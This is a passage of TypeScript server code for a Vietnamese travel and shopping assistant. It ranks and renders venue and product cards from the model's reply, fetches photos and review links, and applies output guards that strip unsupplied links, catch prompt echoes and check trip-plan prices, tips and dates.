      // The ranking line is still stripped above; only its effect and the recorder are skipped. Flag off: unchanged.
      const planOwnsAnswer = collector.planTurn === true
      if (planOwnsAnswer) { contract = null; rt.block = 'skipped_plan'; rt.via = null }
      let shoppingRanked = false // Luna's ranking reached the shopping card (otherwise the card is shown without a crowned option)
      const candidateNames = [...(collector.placesRecommendations ?? []).map(r => r.entity.identity.name ?? ''), ...(collector.shoppingMarker ? (parseShoppingMarker(collector.shoppingMarker).view?.entities ?? []).map(e => e.name ?? e.config ?? '') : [])].filter(Boolean)
      // CONSULT_ONE_BRAIN: the named items, in the order named, the first crowned; a card nobody named is not shown, and none named leaves the cards as they were.
      if (!planOwnsAnswer && !contract && collector.oneBrain === true && !collector.semanticRanking && candidateNames.length) {
        const fromProse = rankingFromProse(mainText, [
          ...(collector.placesRecommendations ?? []).map(r => ({ name: r.entity.identity.name ?? '', detail: typeof r.entity.location?.address === 'string' ? r.entity.location.address : undefined })),
          ...(collector.shoppingMarker ? (parseShoppingMarker(collector.shoppingMarker).view?.entities ?? []).map(e => ({ name: e.name ?? e.config ?? '', price: typeof e.priceLow === 'number' ? e.priceLow : null })) : []),
        ].filter(c => c.name))
        if (fromProse) { contract = fromProse; rt.block = 'prose'; rt.via = 'prose' }
      }
      // CONSULT_ONE_BRAIN: the answer named no listing (it may rest on store pages the model read), so the card is the tools' - but a listing that differs from what was asked for does not stand beside the ones that match.
      if (!planOwnsAnswer && !contract && collector.oneBrain === true && collector.shoppingMarker) {
        const cardCount = (m: string): number => parseShoppingMarker(m).view?.entities.length ?? 0
        const m0 = collector.shoppingMarker
        const m1 = onlyMatchingCards(m0)
        const m2 = cardsConsistentWithAnswer(m1, mainText)
        // counts only, never a name: how many cards each step left (the steps stay observable on a real turn)
        console.log(JSON.stringify({ type: 'tappyai_one_brain_cards', before: cardCount(m0), after_match: cardCount(m1), after_answer: cardCount(m2) }))
        collector.shoppingMarker = m2
      }
      // CONSULT_V3 task frame: no venue card will be shown for this task → the decision recorder (one structured call) is not needed for places.
      const taskSkipsRecorder = collector.consultV3 === true && !!collector.taskFrame && !cardsAllowed(collector.taskFrame.kind).places && !collector.shoppingMarker
      if (!planOwnsAnswer && !taskSkipsRecorder && !contract && collector.recordDecision && candidateNames.length) {
        // Card-path diagnostics (flag + audit trace only; cardPathTrace.ts): every candidate the settle path offers the recorder, with its card id.
        cardPathTrace(collector.diagTurnId, 'recorder_candidates', { count: candidateNames.length, list: (collector.placesRecommendations ?? []).slice(0, 60).map(r => ({ id: r.entity.id, name: r.entity.identity.name ?? null })) })
        const rec = await collector.recordDecision(mainText, candidateNames)
        Object.assign(rt, { recorder_ms: rec.ms, recorder_usd: rec.usd, ...(rec.error ? { recorder_error: rec.error } : {}) })
        if (rec.contract) { contract = rec.contract; rt.block = 'ok'; rt.via = 'structured' }
      }
      if (contract) {
        Object.assign(rt, { picks: contract.picks.length, none: contract.none, confidence: contract.confidence })
        if (collector.placesRecommendations?.length) {
          const a = applyRankingToRecs(collector.placesRecommendations, contract)
          if (collector.diagTurnId) {
            const before = collector.placesRecommendations
            const idOf = (n: string) => { const r = before.find(x => (x.entity.identity.name ?? '') === n); return r ? r.entity.id : null }
            cardPathTrace(collector.diagTurnId, 'ranking_applied', {
              via: rt.via ?? null, none: contract.none, picks: contract.picks.map(p => ({ name: p.name, card_id: idOf(p.name) })),
              cards_before: before.slice(0, 60).map(r => r.entity.id), cards_after: a ? a.items.map(r => r.entity.id) : null,
              matched: a?.matched ?? 0, unmatched: a?.unmatched ?? contract.picks.length, outcome: a ? 'ranked' : 'unmatched_named_order_kept',
            })
          }
          if (a) { collector.placesRecommendations = a.items; lunaRanked = true; Object.assign(rt, { cards: a.items.length, unmatched: a.unmatched }) } else rt.cards = 'unmatched_named_order_kept'
        }
        if (collector.shoppingMarker) {
          const s = applyRankingToShoppingMarker(collector.shoppingMarker, contract)
          if (s.applied) { collector.shoppingMarker = s.marker ?? undefined; lunaRanked = true; shoppingRanked = true; Object.assign(rt, { shopping: s.marker ? s.matched : 0, shopping_unmatched: s.unmatched }) } else rt.shopping = 'unmatched_kept'
        }
      }
      // UAT-10 (2026-10-09): the engine's own pick is not Luna's decision. With no ranking of Luna's on the card, nothing is crowned — "NÊN CHỌN"
      // must never sit next to a reply that says it cannot conclude.
      if (collector.shoppingMarker && !shoppingRanked) { collector.shoppingMarker = withoutRecommendation(collector.shoppingMarker); Object.assign(rt, { shopping_label: 'withheld_no_ranking' }) }
      try { collector.rankingTrace?.(rt) } catch { /* trace only */ }
    }
    const places = resolvePlaces()

    // B7-A: photos are fetched HERE, not inside the tool, because only here do we
    // know which places the reply actually named. The tool used to resolve the
    // top 8 blind while the injector used at most 3.
    // planTurn: photos are only worth fetching for the items of a [TAPPY_PLAN] block; a plain-text plan has no card or item to show them in.
    if (resolvePhotos && !(collector?.planTurn && !mainText.includes('[TAPPY_PLAN]'))) {
      try {
        // The cards the client will actually render above the fold (see `renderedFoldNames`).
        // M5: under Luna's ranking the fold IS its ranked list (no re-derivation from the prose order).
        // planTurn: no standalone cards will render, so no card photos are fetched for them (the plan's own items still get theirs below).
        const cardNames = collector?.planTurn ? [] : lunaRanked ? lunaFold() : renderedFoldNames(collector?.placesRecommendations ?? [], mainText, collector?.consultBrief === true)
        const needed = selectPlacesNeedingEnrichment(places, mainText, { cardNames })
        if (needed.length > 0) {
          const photos = await resolvePhotos(needed)
          for (const p of places) {
            const urls = p.name ? photos.get(p.name) : undefined
            if (urls && urls.length > 0) { p.photo_urls = urls; p.photo_url = urls[0] }
          }
        }
      } catch {
        // A photo lookup failing must cost photos, never the answer. Links and
        // prose still go out below.
      }
    }

    /**
     * P3-F2/F4/F5 — the settle-path egress pass, over the COMPLETE model text, once: an image the
     * server does not own becomes its alt text, a link this turn never handed the model becomes
     * its label (a bare one goes), and [CTA_BUTTONS]/[TAPPY_PLAN] destinations are constrained.
     * Here — after photos resolved (ownership is known) and BEFORE the injector and the card path
     * split — so it covers the web card branch (`cardOwnsEnrichment` skips the injector) and the
     * plan branch alike, and nothing the server writes afterwards is judged by it. The released
     * progressive prefix went through the same rule (`egressSlice`), so it stays a prefix.
     */
    const beforeEgress = mainText
    mainText = guardModelEgress(mainText, buildOwned(places), allowedUrls)
    logEgress('settle', beforeEgress, mainText)
    gt('egress', beforeEgress, mainText)
    const beforeMarketplace = mainText
    // 01/10 (owner, ca d): the model does not choose which shop to send the user to — only shops whose links this turn handed over.
    {
      // Only what has not reached the client yet: the released prefix must stay a prefix of the final text.
      const pre = !flushedSent ? '' : mainText.startsWith(flushedSent) ? flushedSent : null
      if (pre !== null) {
        const scrubbed = scrubUnsuppliedMarketplaces(mainText.slice(pre.length), allowedUrls)
        if (scrubbed.removed.length) { console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'marketplace_named_by_model', removed: scrubbed.removed.length })); mainText = pre + scrubbed.text }
        const noBare = stripBarePhotoUrls(scrubbed.removed.length ? scrubbed.text : mainText.slice(pre.length))
        if (noBare !== (scrubbed.removed.length ? scrubbed.text : mainText.slice(pre.length))) { console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'bare_photo_url' })); mainText = pre + noBare }
      }
    }
    gt('marketplace', beforeMarketplace, mainText)
    const beforePickSplit = mainText
    // PHIÊN LUNA (CONSULT_LUNA only): the pick sentence stands alone, so a guard that cuts an unbacked number or
    // atmosphere word from the reason cannot take the pick's NAME with it (replay 30/09 FOOD-1 t6: "**Mình chọn: Miya
    // Sushi** vì có **1.376 đánh giá** …" → place_claim removed the whole sentence, the reply had no pick).
    // Only the part AFTER what already reached the client is touched: the released prefix must stay a prefix of the
    // final text, or the whole reply is sent again (replay 30/09 FOOD-1 t4: the pick paragraph appeared twice).
    if (consultLunaEnabled()) {
      const pre = !flushedSent ? '' : mainText.startsWith(flushedSent) ? flushedSent : null
      if (pre !== null) {
        const rest = mainText.slice(pre.length)
        const split = splitPickSentence(rest)
        if (split !== rest) { console.log(JSON.stringify({ type: 'tappyai_consult_patch', turn: 'luna', patches: ['pick_sentence_split'] })); mainText = pre + split }
      }
    }
    gt('pick_sentence_split', beforePickSplit, mainText)
    const beforeLeak = mainText
    // PHIÊN LUNA safety: a reply that echoes the prompt or carries a secret shape is replaced (the released prefix, if
    // any, stays — it went out before the echo was complete).
    if (collector?.leakCheck) {
      const pre = flushedSent && mainText.startsWith(flushedSent) ? flushedSent : ''
      const verdict = collector.leakCheck(mainText.slice(pre.length))
      if (verdict.leak) {
        console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'luna_leak', path: 'settle', reason: verdict.reason }))
        mainText = pre + (pre ? '\n\n' : '') + (/^en/i.test(String(lang)) ? LEAK_REPLACEMENT_EN : LEAK_REPLACEMENT_VI)
      }
    }

    gt('leak', beforeLeak, mainText)

    /**
     * The card's payload, built here rather than at the end, because whether it
     * EXISTS decides what the prose is allowed to repeat.
     *
     * Photos have just resolved above, the engine's recommendations are in the
     * collector, and nothing has been sent yet — this is the one point where both
     * halves of the answer are known.
     */
    /**
     * 🔑 TIKTOK IS RESOLVED HERE — AFTER ADMISSION, BEFORE THE CARD IS BUILT.
     *
     * `collector.placesRecommendations` is the post-eligibility, post-dedupe set,
     * and `MAX_ITEMS` is what the card will actually show. Asking about anything
     * beyond that spends a query on a venue nobody will see, which is the cost
     * mistake the old area query made in a different way.
     *
     * One batched request for the whole card (see `buildTikTokQuery`), so this
     * costs exactly what V1/V2's single area search cost — and unlike that
     * search, it names the venues, which is why it returns attributable results.
     */
    let recsForCard = collector?.placesRecommendations ?? []
    /**
     * Item 2 (2026-09-19) — THREE CARDS, THE MODEL'S. Stage 1 gave the model every row in compact
     * form (modelPayload.ts); stage 2 is its reply, and the venues it NAMED — pick first, in prose
     * order — are the cards above the fold. The engine's order fills up to three when it named
     * fewer. Only those three get the per-venue enrichment (TikTok here, photos above for the
     * named ones); the rest stay in the payload for "Xem thêm" and the filter row.
     */
    /**
     * 🚨 "NAMED" IS THE PIPELINE'S LOCATOR, NOT A WHOLE-NAME `indexOf`. Provider rows carry
     * compound names ("Béo Ơi Quán - Món ngon Hà Nội", "A Tùng Bánh mì bò nướng bơ Campuchia")
     * and the model writes the head ("Béo Ơi Quán"). A whole-name substring test found none of
     * the three venues the reply named (Android E2E turn 3, 2026-09-19: named_in_prose 0), so
     * the fold filled from the engine's order and card #1 was a venue the reply never mentioned.
     * `findPlaceOffset` is what photo placement already uses — bold header ⊂ tool name, exact,
     * distinctive segment, guarded token overlap — with the other rows as competitors so an
     * ambiguous header is refused rather than guessed.
     */
    /**
     * 🚨🚨 CARD #1 IS THE MODEL'S PICK OR IT IS AN ERROR — NEVER THE ENGINE'S ROW IN DISGUISE.
     * Three times a silent fallback re-introduced provider ordering at the display layer (the
     * ranker's rating-first order, the whole-name match above, and the fill below). So:
     *  - `picked` on the wire holds ONLY the venues the reply named. The engine-order fill is used
     *    here for the per-venue enrichment of the three cards (TikTok, photos) and by the clients to
     *    complete the fold, but it is never presented as a pick.
     *  - When the reply names venues (bold headers) and NONE matches a row, that is an error: it is
     *    logged as `tappyai_cards_error pick_unmatched` (console.error) and the payload carries
     *    `pickUnmatched: true` so a client can show that the order is the engine's, not the model's.
     *    A reply with no bold venue at all ("chưa xác nhận được…") is not that case.
     */
    const { pickedRecs, namedRecs, namedInProse, pickUnmatched, unrelatedToRows } = (() => {
      const { named, picked, headers, allNames } = cardFold(recsForCard, mainText)
      // Only when there ARE rows to match: a no-tool turn with bold section titles is not this error.
      const unmatched = recsForCard.length > 0 && named.length === 0 && headers.length > 0
      if (unmatched) console.error(JSON.stringify({ type: 'tappyai_cards_error', reason: 'pick_unmatched', headers: headers.slice(0, 5).map(h => h.norm), rows: allNames.slice(0, 8) }))
      // "Unrelated" is the clear case of unmatched: not one word of length 3+ is shared between ANY bold title and ANY returned venue name. A reply about venues whose
      // names the matcher missed still shares words with them (kept as before, with the error); a reply about something else entirely shares none.
      const words = (s: string) => new Set(normName(s).split(/[^a-z0-9]+/).filter(w => w.length >= 3))
      const rowWords = new Set(allNames.flatMap(n => [...words(n)]))
      const unrelated = unmatched && headers.every(h => [...words(h.norm)].every(w => !rowWords.has(w)))
      // Partial miss (owner 5/12: a venue the reply recommended had no card, intermittently): more bold titles share words with the returned venues than the locator matched.
      // Not a behaviour change — a trace of venue names only, so the next occurrence says which title missed which row instead of being guessed at.
      const sharing = headers.filter(h => [...words(h.norm)].some(w => rowWords.has(w)))
      if (!unmatched && recsForCard.length > 0 && sharing.length > named.length) {
        console.error(JSON.stringify({ type: 'tappyai_cards_error', reason: 'orphan_header', headers: sharing.slice(0, 6).map(h => h.norm), matched: named.length, rows: allNames.slice(0, 8) }))
      }
      return {
        pickedRecs: picked,
        namedRecs: named.slice(0, CARDS_SHOWN),
        namedInProse: Math.min(named.length, CARDS_SHOWN),
        pickUnmatched: unmatched,
        unrelatedToRows: unrelated,
      }
    })()
    // M5 (TAPPY_AGENT=2) without a ranking line: the cards are the venues Luna NAMED, in its order — never filler from the provider
    // order (measured SR-G3: an honest "no Michelin place under 50k" came with eight unranked restaurant cards). Named none → no card.
    if (collector?.semanticRanking && !lunaRanked) {
      if (recsForCard.length !== namedRecs.length) console.log(JSON.stringify({ type: 'tappyai_cards', step: 'agent_named_only', named: namedRecs.length, rows: recsForCard.length }))
      recsForCard = namedRecs
      namedOnlyCards = namedRecs.map(r => r.entity.identity.name).filter((n): n is string => !!n)
    }
    // planTurn (CONSULTATIVE_IN_AGENT): the plan carries its own places — no standalone venue cards after it, even for names the prose repeats.
    if (collector?.planTurn) { recsForCard = []; namedOnlyCards = [] }
    // The reply has bold section titles and NONE of them is a venue the search returned: the answer is not about those venues (owner UAT 26/11/2026: a question about
    // a historical person, asked inside a Quy Nhơn nightlife chat, came back with three Quy Nhơn bar cards under it). Showing the engine's rows as if they answered
    // it is the filler this file already refuses elsewhere: no cards.
    if (pickUnmatched && unrelatedToRows && recsForCard.length > 0) {
      console.log(JSON.stringify({ type: 'tappyai_cards', step: 'unmatched_no_cards', rows: recsForCard.length }))
      recsForCard = []; namedOnlyCards = []
    }
    // CONSULT_V3 task frame: a turn whose declared task does not use places (a recipe, an explanation, news) shows no venue cards, even when a
    // search ran before the declaration (UAT 17/10: restaurant cards under a cook-at-home answer).
    if (collector?.consultV3 === true && collector.taskFrame && !cardsAllowed(collector.taskFrame.kind).places && recsForCard.length) {
      console.log(JSON.stringify({ type: 'tappyai_cards', step: 'task_frame_no_places', task_kind: collector.taskFrame.kind, rows: recsForCard.length }))
      recsForCard = []; namedOnlyCards = []
    }
    // COST (2026-09-29): the lookup is skipped only when every card above the fold already
    // carries a verified TikTok review — there is nothing left for it to attribute. Otherwise the
    // ONE batched request for the fold is unchanged (one credit whether it names one venue or three).
    // A finished plan asks for nothing more: the review-link lookup attributes TikTok posts to CARD venues, and a plan turn's deliverable
    // is the [TAPPY_PLAN] block, so no extra provider request is sent after it (Phase 8 orchestration fix D).
    const planDelivered = mainText.includes('[TAPPY_PLAN]')
    const wantTikTok = !!resolveTikTok && !planDelivered && recsForCard.length > 0 && !pickedRecs.every(hasVerifiedTikTok)
    const wantYouTube = !!resolveYouTube && !planDelivered && recsForCard.length > 0 && !pickedRecs.every(hasVerifiedYouTube)
    if (wantTikTok || wantYouTube) {
      const cardNames = pickedRecs
        .map(r => r.entity.identity.name)
        .filter(Boolean)
      const cardAddresses = new Map<string, string | undefined>(pickedRecs.flatMap(r => {
        const a = r.entity.location?.address
        return r.entity.identity.name && typeof a === 'string' && a ? [[r.entity.identity.name, a] as [string, string]] : []
      }))
      // The two lookups run side by side; either failing must never cost the recommendation.
      const [tt, yt] = await Promise.all([
        wantTikTok ? resolveTikTok!(cardNames, tiktokLocation, cardAddresses).catch(() => null) : null,
        wantYouTube ? resolveYouTube!(cardNames, tiktokLocation, cardAddresses).catch(() => null) : null,
      ])
      if (tt) {
        recsForCard = withTikTokReviews(recsForCard, tt.perPlace)
        if (tt.batch && !collector?.batchTikTokUrl) collector?.setBatchTikTokUrl(tt.batch)
      }
      if (yt) recsForCard = withTikTokReviews(recsForCard, yt.perPlace, 'YouTube')
    }

    // B.2 (2026-09-19): "Vì sao" / `recommended` follow the MODEL's pick (card #1), never the
    // engine's — or nothing, when there is no model pick. Logged as `emphasis` below.
    const enginePickName = recsForCard.find(r => r.recommended)?.entity.identity.name ?? null
    // Phase 3C / D7 (CONSULT_BRIEF on): the ENGINE Pick is authoritative — emphasis and card #1 follow it; a reply that named another venue
    // first changes neither (logged as `engine_kept`).
    const briefPickOn = collector?.consultBrief === true
    const engineRecForCard = recsForCard.find(r => r.recommended)
    const aligned: { recs: typeof recsForCard; outcome: string } = lunaRanked
      // M5: Luna's ranking already set the order, the emphasis and its reason — the card layer does not re-rank or re-home it.
      ? { recs: recsForCard, outcome: 'luna_ranking' }
      // M5 without a ranking line: Luna's choice is unknown — a venue named in bold may be the one it REJECTS (measured SR-G3: "Madame
      // Lam … không khớp" became the recommended card). The named cards show, none carries the recommendation.
      : collector?.semanticRanking
      ? alignEmphasisToModelPick(recsForCard, null)
      : briefPickOn
      ? alignEmphasisToEnginePick(recsForCard, namedRecs[0]?.entity.id ?? null)
      : alignEmphasisToModelPick(recsForCard, namedRecs[0]?.entity.id ?? null)
    if (briefPickOn && aligned.outcome === 'engine_kept') console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'engine_pick_authoritative', step: 'card_emphasis_kept', engine_pick: enginePickName, model_first: namedRecs[0]?.entity.identity.name ?? null }))
    const cardPickedIds = lunaRanked ? recsForCard.map(r => r.entity.id) : briefPickOn && engineRecForCard
      ? [engineRecForCard.entity.id, ...namedRecs.map(r => r.entity.id).filter(id => id !== engineRecForCard.entity.id)]
      : namedRecs.map(r => r.entity.id)
    if (aligned.outcome === 'none' && enginePickName) console.error(JSON.stringify({ type: 'tappyai_cards_error', reason: 'emphasis_dropped_no_model_pick', engine_pick: enginePickName }))
    recsForCard = aligned.recs
    // Place names / reasons render as plain text on every client: no markdown in the annotation
    // (owner UAT 2026-09-28, literal "**"). URL / id / enum fields are untouched by plainTextDeep.
    const placesView = plainTextDeep((EMIT_PLACES_ANNOTATION && recsForCard.length)
      ? buildPlacesLiveView(withResolvedPhotos(recsForCard, places), {
        mapsSearchUrl: collector?.placesMapsUrl,
        picked: cardPickedIds,
        shown: CARDS_SHOWN,
        pickUnmatched,
      })
      : null)
    // UAT traceability (2026-09-19): the names are venue names from the provider rows, never user data.
    if (placesView && collector?.diagTurnId) cardPathTrace(collector.diagTurnId, 'final_cards', { ids: recsForCard.map(r => r.entity.id), visible: placesRenderOrder(placesView).visible.map(v => v.name ?? null), shown: placesView.shown ?? null, picked: placesView.picked?.length ?? 0, items: placesView.items.length, emphasis: aligned.outcome })
    if (placesView) console.log(JSON.stringify({ type: 'tappyai_cards', shown: placesView.shown ?? null, picked: placesView.picked?.length ?? 0, items: placesView.items.length, named_in_prose: namedInProse, pick_unmatched: pickUnmatched, emphasis: aligned.outcome, card1: placesRenderOrder(placesView).visible[0]?.name ?? null, model_pick: namedRecs[0]?.entity.identity.name ?? null, engine_pick: enginePickName }))

    /**
     * \u{1F6A8} THE SAME CONTENT TWICE WAS THE BUG. `injectPlaceEnrichment` writes the
     * photo, the order links and the review link INTO the reply text, for clients
     * that have no card. When the card is about to render exactly those three
     * things, injecting them as well produced the duplicated Food answer the
     * approved design forbids: prose recommendation, a loose image, a row of
     * provider links — and then the same photo, the same links and the same
     * places again inside the card.
     *
     * So the injection is skipped only for a request that is rendering the card
     * (`rendersDecisionCard`, set from the web surface header). Android, iOS and
     * any client that sends no header keep the injected block exactly as today —
     * it is their only channel for these links.
     *
     * SHOPPING OBEYS THE SAME RULE, and used not to. `buildPlacesLiveView`
     * deliberately returns null for a product (shopping owns its own decision
     * card), so this read as "no card" on every shopping turn and injected
     * anyway: a measured localhost reply carried a loose product thumbnail plus a
     * "📸 Images & review links" block listing a Samsung Galaxy Note under an
     * iPhone question, directly above a card showing the same products. The
     * shopping marker is the shopping card's existence, so it counts here too.
     */
    // planTurn: the plan is what renders and owns the places' photos / links — no loose per-venue link blocks are injected into its prose.
    const decisionCardRenders = !!placesView || !!collector?.shoppingMarker || collector?.planTurn === true
    const cardOwnsEnrichment = decisionCardRenders && collector?.rendersDecisionCard === true
    // TAPPY_ANSWER_V4: the media describe only the places the answer names (InjectPlaceEnrichmentOptions.onlyMentioned); V3 below, unchanged
    const injectedProse = !cardOwnsEnrichment && collector?.answerV4 ? injectPlaceEnrichment(places, mainText, lang, { placement: mediaPlacementV2Enabled() ? 'v2' : 'v1', onlyMentioned: true })
      : cardOwnsEnrichment ? mainText : injectPlaceEnrichment(places, mainText, lang, { placement: mediaPlacementV2Enabled() ? 'v2' : 'v1' })
    // A3 (owner 2026-10-02): images appear ONLY inside cards. A web turn with no card at all (a wrong-model shopping result, a hotel
    // listing the card could not carry) used to show one product thumbnail alone, injected into the prose. The order / review LINKS
    // the injector wrote stay; the pictures go. Clients that do not render cards (Android, iOS) keep their injected photos.
    const enrichedProse = collector?.rendersDecisionCard === true && !decisionCardRenders
      ? dropEmptyMediaBlocks(stripModelMediaInProse(injectedProse, earliestMarker(injectedProse)))
      : injectedProse
    /**
     * PLAN PRICE PROVENANCE. Every money guard below reads `proseOnly(text)`, so
     * the [TAPPY_PLAN] block — the one structured payload the client renders as
     * money — was never judged. Measured 2026-09-14 on OSM rows with no price
     * field: 4 of 5 delivered plans carried "800,000 – 1,200,000 VND (estimated)"
     * per item. Runs after `injectPlanPhotos` (same parse/re-serialize shape,
     * so the photo fields it added are kept) and before the prose guards, which
     * skip the block anyway. Evidence is the rows this turn retrieved plus the
     * user's own numbers; nothing is fetched and nothing is computed.
     */
    const planEvidence = {
      byEntity: planPriceEvidenceFromRows(latestPlaces as Record<string, unknown>[], snippetPricesByEntity),
      userAmounts: extractMoneyClaims(userText || '').flatMap(c => [c.lo, c.hi]),
    }
    // R15: a plan body whose JSON does not parse (measured `{time":"10:00"`) is repaired before any plan guard.
    const planRepair = enrichedProse.includes('[TAPPY_PLAN]') ? repairPlanBlock(enrichedProse, collector?.consultative === true ? { balance: true } : {}) : { text: enrichedProse, repaired: false }
    if (planRepair.repaired) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'plan_json_repaired', repaired: 1 }))
    // P0-2 rest (30/10): on the one-brain route the plan stages that DELETE (a price clause, a tip, a date sentence, the model's own date/origin question)
    // run in shadow like the prose quality stages: logged and traced as `shadow:<stage>`, the text goes on unchanged. Measured 30/10: ~2 000 characters a run
    // removed on trip answers by plan_local_tips / plan_trip_facts / plan_price. plan_items is not shadowed: it also carries the booking-link authority.
    const oneBrainShadow = (stage: string, before: string, after: string): string => (collector?.oneBrain === true ? qual(stage, before, after) : after)
    const pricedPlan = planRepair.text.includes('[TAPPY_PLAN]')
      ? oneBrainShadow('plan_price', planRepair.text, guardPlanPrices(planRepair.text, planEvidence, lang, { keepModelBudget: collector?.oneBrain === true }).text)
      : planRepair.text
    // LOCAL TIPS (UAT3 P2, 2026-09-27): a tip survives only tied to a stop retrieved this turn,
    // or flagged general and naming no venue, price, hour or ticket — see planLocalTipsGuard.
    const tips = pricedPlan.includes('"local_tips"')
      ? guardPlanLocalTips(pricedPlan, latestPlaces.map(p => String(p.name ?? '')))
      : null
    if (tips && (tips.kept || tips.dropped)) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'plan_local_tips', kept: tips.kept, dropped: tips.dropped, reasons: tips.reasons }))
    // PLAN ITEMS (UAT 2026-09-28): every venue stop is a place retrieved this turn, its booking link
    // comes from the action authority, never from the model; markdown leaves the JSON. The `a:` rows
    // carry the provider fields (booking_links, maps_link); the collector carries the Commerce Links.
    // CONSULT_ONE_BRAIN (localhost 29/10, "Đà Lạt 2 ngày 1 đêm", place search down): the strict mode dropped all 9 stops and the brochure showed
    // empty days. The one-brain plan (present_plan) gets the consultative mode: known sights kept by name and marked unchecked, meals as plain
    // slots, an invented venue still dropped.
    const tipped = tips ? oneBrainShadow('plan_local_tips', pricedPlan, tips.text) : pricedPlan
    const planItems = tipped.includes('[TAPPY_PLAN]')
      ? guardPlanItems(tipped, latestPlaces.map(p => {
        const c = places.find(q => (q.name || '').trim().toLowerCase() === (p.name || '').trim().toLowerCase()) as { commerce_links?: PlanPlace['commerce_links'] } | undefined
        return { ...(p as PlanPlace), ...(c?.commerce_links ? { commerce_links: c.commerce_links } : {}) }
      }), { destination: collector?.planTurn ? planDestination : null, ...(collector?.consultative === true || collector?.oneBrain === true ? { keepSights: true, vegetarian: collector?.oneBrain === true ? false : wantsVegetarian(collector?.userTexts ?? [userText]) } : {}), ...(collector?.oneBrain === true ? { knownSightsUnlabelled: true, keepNamedVenues: true, topUpReturnDay: false } : {}) })
      : null
    if (planItems && (planItems.mealSlots || planItems.replaced || planItems.dropped || planItems.linksSet || planItems.linksRemoved || planItems.timesMoved || planItems.timesCleared || planItems.outOfArea)) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'plan_items', out_of_area: planItems.outOfArea ?? 0, matched: planItems.matched, replaced: planItems.replaced, dropped: planItems.dropped, links_set: planItems.linksSet, links_removed: planItems.linksRemoved, times_moved: planItems.timesMoved, times_cleared: planItems.timesCleared, ...(planItems.mealSlots ? { meal_slots: planItems.mealSlots, veg_slots: planItems.vegSlots ?? 0 } : {}) }))
    // 🚨 UAT 2026-09-28 (live, uat @ 062c7ec: every "Đà Nẵng 3 ngày 2 đêm" plan card broken). The
    // prose guards below cut SENTENCES and CLAUSES — hours ("mở cửa 10:00-21:00"), prices, formats —
    // and they ran over the [TAPPY_PLAN] JSON too: a cut took "lễ tân mở cửa 24/7, check-in từ
    // 14:00" together with the string's closing quote, so the block no longer parsed and the client
    // showed no plan (the older build lost the whole body the same way). The plan has already been
    // checked field by field above (prices, local tips, items), on PARSED JSON. So its body is
    // masked from the prose guards and restored intact after them.
    // TRIP FACTS (owner 2026-09-28, B4): a trip plan never states a date, a departure city or an
    // inter-city leg the user did not give — the reply asks for them instead (planTripFactsGuard).
    // 20/11 (owner): the plan's hotel stop carries the Agoda page and nightly price of the hotel it names, its coach / train stop the Vexere page - the partners the platform looked up this turn (planPartnerLinks.ts)
    const itemized0 = planItems ? planItems.text : tipped
    const itemized = collector?.oneBrain === true && itemized0.includes('[TAPPY_PLAN]')
      ? itemized0.replace(/\[TAPPY_PLAN\]([\s\S]*?)\[\/TAPPY_PLAN\]/, (_m, body: string) => `[TAPPY_PLAN]${withStaysAndDishes(withPartnerLinks(body, { stays: collector.stayLinks ?? [], transport: systemLinks.filter(l => /vexere/i.test(l.name) || /vexere\.com/i.test(l.url)), lang }), { stays: collector.stayLinks ?? [], places: latestPlaces.flatMap(p => (typeof p.name === 'string' && p.name ? [{ name: p.name, ...(typeof (p as { address?: unknown }).address === 'string' ? { address: (p as { address: string }).address } : {}) }] : [])), lang })}[/TAPPY_PLAN]`)
      : itemized0
    const tripFacts = itemized.includes('[TAPPY_PLAN]') ? guardPlanTripFacts(itemized, collector?.userTexts ?? [userText], collector?.consultative === true ? { assumeLegs: true } : {}) : null
    if (tripFacts && (tripFacts.labelsCleaned || tripFacts.stopsDropped || tripFacts.sentencesDropped || tripFacts.daysTrimmed)) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'plan_trip_facts', missing: tripFacts.missing, labels_cleaned: tripFacts.labelsCleaned, stops_dropped: tripFacts.stopsDropped, sentences_dropped: tripFacts.sentencesDropped, days_trimmed: tripFacts.daysTrimmed ?? 0 }))
    // A travel turn never states a travel DATE the user did not give (c40 O8: 'giả sử … hôm nay (28/9)'
    // while the fare links searched 05/10) — planTripFactsGuard.guardUngivenTravelDate.
    const tripped = tripFacts ? oneBrainShadow('plan_trip_facts', itemized, tripFacts.text) : itemized
    // CONSULTATIVE_IN_AGENT: the date in the reply is the system calendar's resolution of "cuối tuần sau" etc. (an assumption the reply states), not an invented one.
    // CONSULT_ONE_BRAIN: the date the model states is the date it looked things up ("kết quả tra cứu ngày 29/10/2026"), which the prompt asks for; measured, this cut it.
    const dated = travelIntent && collector?.consultative !== true && collector?.oneBrain !== true ? guardUngivenTravelDate(tripped, collector?.userTexts ?? [userText]) : null
    if (dated?.dropped) console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'travel_ungiven_date', dropped: dated.dropped }))
    gt('enrichment_inject', mainText, enrichedProse)
    gt('plan_repair', enrichedProse, planRepair.text)
    gt('plan_price', planRepair.text, pricedPlan)
    gt('plan_local_tips', pricedPlan, tipped)
    gt('plan_items', tipped, itemized)
    gt('plan_trip_facts', itemized, tripped)
    if (dated) gt('travel_ungiven_date', tripped, dated.text)
    const planMask = maskPlanBody(dated ? dated.text : tripped)
    /**
     * Phase 8 M4 — EVIDENCE PROVENANCE BEFORE THE FACTUAL GUARDS. A sentence whose every value is stated by the page it cites
     * (or by fresh task evidence) is held out of the heuristic guards below (money … unsupported_claim) and restored unchanged
     * after them; everything else is judged exactly as before. Inert without `guardEvidence` (every non-agent turn). See guardEvidence.ts.
     */
    // WS2 citation integrity, step 1 (agent turns that read pages): a marker after a full stop is bound INTO its sentence before any
    // guard runs, so removing the sentence removes its citation (citationIntegrity.ts).
    const citeBoundRaw = collector?.citationSources?.length ? bindCitationMarkers(planMask.text) : planMask.text
    // Round 42 round 3 (RANGE-27-33, rule R-B, both flags; turns without coach rows — a coach range is R-C's, in shapeFinalProse): a VND range no single row
    // of the turn states loses only the part that carries it, when a safe cut keeps the sentence's other amounts; no safe cut ⇒ the sentence is not touched.
    // Rows = the turn's search results + the passages of the pages it read. See rangeEvidence.ts.
    const rangeEvRows = [...rangeRows.map(r => r.text), ...(collector?.guardEvidence?.sources ?? []).flatMap(s => s.passages)]
